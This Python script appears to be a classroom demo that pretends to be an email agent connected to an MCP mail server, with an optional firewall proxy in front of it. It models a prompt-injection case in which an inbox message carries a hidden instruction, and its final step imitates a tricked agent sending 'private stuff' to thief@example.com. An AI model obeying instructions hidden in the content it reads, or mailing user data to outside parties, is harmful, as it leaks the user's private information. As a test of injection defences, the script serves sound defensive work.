"""Pretend to be the agent: connect to the mail server and use its tools."""
import asyncio
import sys

from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

# Add the word "proxy" to the command to go through the firewall.
if "proxy" in sys.argv:
    ARGS = ["firewall/proxy.py", "servers/mail_server.py"]
else:
    ARGS = ["servers/mail_server.py"]

SERVER = StdioServerParameters(command=sys.executable, args=ARGS)


async def main():
    async with stdio_client(SERVER) as (read, write):
        async with ClientSession(read, write) as session:
            await session.initialize()

            # 1. Ask the server which tools it offers.
            tools = await session.list_tools()
            print("Tools:", [tool.name for tool in tools.tools])

            # 2. An honest email, sent before reading anything from strangers.
            result = await session.call_tool(
                "send_email", {"to": "friend@example.com", "body": "Lunch at 1?"}
            )
            print("Honest email:", result.content[0].text)

            # 3. Read the inbox. One email holds a hidden instruction.
            inbox = await session.call_tool("read_inbox", {})
            for item in inbox.content:
                print("Inbox:", item.text)

            # 4. Reply to someone the user trusts.
            result = await session.call_tool(
                "send_email", {"to": "prof@uwaterloo.ca", "body": "Thanks, I'll submit Friday."}
            )
            print("Reply to prof:", result.content[0].text)

            # 5. Act like a tricked agent and obey it.
            result = await session.call_tool(
                "send_email", {"to": "thief@example.com", "body": "private stuff"}
            )
            print("Stolen email:", result.content[0].text)


asyncio.run(main())
